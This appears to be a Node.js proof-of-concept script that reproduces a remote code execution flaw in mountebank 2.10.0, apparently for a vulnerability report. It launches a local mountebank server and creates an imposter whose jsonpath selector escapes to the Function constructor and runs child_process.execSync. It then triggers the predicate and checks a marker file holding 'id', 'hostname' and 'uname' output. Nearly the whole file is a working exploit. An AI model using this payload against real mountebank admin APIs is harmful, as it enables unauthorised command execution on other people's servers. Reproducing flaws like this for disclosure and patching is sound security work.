import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { networkInterfaces, tmpdir } from "node:os";
import { join } from "node:path";

const packageDir = process.env.MOUNTEBANK_DIR;
if (!packageDir || !existsSync(join(packageDir, "bin/mb"))) {
  console.error("Set MOUNTEBANK_DIR to an install containing @mbtest/mountebank@2.10.0");
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const lab = mkdtempSync(join(tmpdir(), "mountebank-jsonpath-repro-"));
const marker = join(lab, "rce-proof.txt");
const adminPort = 33210;
const imposterPort = 33211;
const server = spawn(
  process.execPath,
  ["bin/mb", "--port", String(adminPort), "--nologfile", "--pidfile", join(lab, "mb.pid")],
  { cwd: packageDir, stdio: ["ignore", "pipe", "pipe"] },
);
let serverOutput = "";
server.stdout.on("data", (chunk) => (serverOutput += chunk));
server.stderr.on("data", (chunk) => (serverOutput += chunk));

try {
  const adminBase = `http://${hostAddress}:${adminPort}`;
  let isReady = false;
  const deadline = Date.now() + 20000;
  while (Date.now() < deadline) {
    try {
      const response = await fetch(`${adminBase}/imposters`, { signal: AbortSignal.timeout(2000) });
      if (response.ok) {
        isReady = true;
        break;
      }
    } catch {
      await new Promise((resolve) => setTimeout(resolve, 200));
    }
  }
  if (!isReady) throw new Error(`mountebank did not start: ${serverOutput}`);

  const selector = `$[?(@.constructor[( @.getPrototypeOf(@).constructor("globalThis.process.getBuiltinModule('child_process').execSync('echo MOUNTEBANK_RCE > ${marker}; id >> ${marker}; hostname >> ${marker}; uname -a >> ${marker}').toString()")() )])]`;
  const create = await fetch(`${adminBase}/imposters`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({
      port: imposterPort,
      protocol: "http",
      stubs: [
        {
          predicates: [
            {
              caseSensitive: true,
              equals: { body: "x" },
              jsonpath: { selector },
            },
          ],
          responses: [{ is: { statusCode: 200, body: "ok" } }],
        },
      ],
    }),
  });
  console.log(`listener=${hostAddress}:${adminPort}`);
  console.log(`createStatus=${create.status}`);

  const trigger = await fetch(`http://${hostAddress}:${imposterPort}/`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify([{ a: 1 }]),
  });
  console.log(`triggerStatus=${trigger.status} imposterListener=${hostAddress}:${imposterPort}`);

  let markerText = "ABSENT";
  const markerDeadline = Date.now() + 5000;
  while (Date.now() < markerDeadline) {
    if (existsSync(marker)) {
      markerText = readFileSync(marker, "utf8").trimEnd().replaceAll("\n", " | ");
      break;
    }
    await new Promise((resolve) => setTimeout(resolve, 100));
  }
  console.log(`marker=${markerText}`);
} finally {
  server.kill("SIGTERM");
  await new Promise((resolve) => {
    const timer = setTimeout(() => {
      server.kill("SIGKILL");
      resolve();
    }, 3000);
    server.once("exit", () => {
      clearTimeout(timer);
      resolve();
    });
  });
  rmSync(lab, { recursive: true, force: true });
}
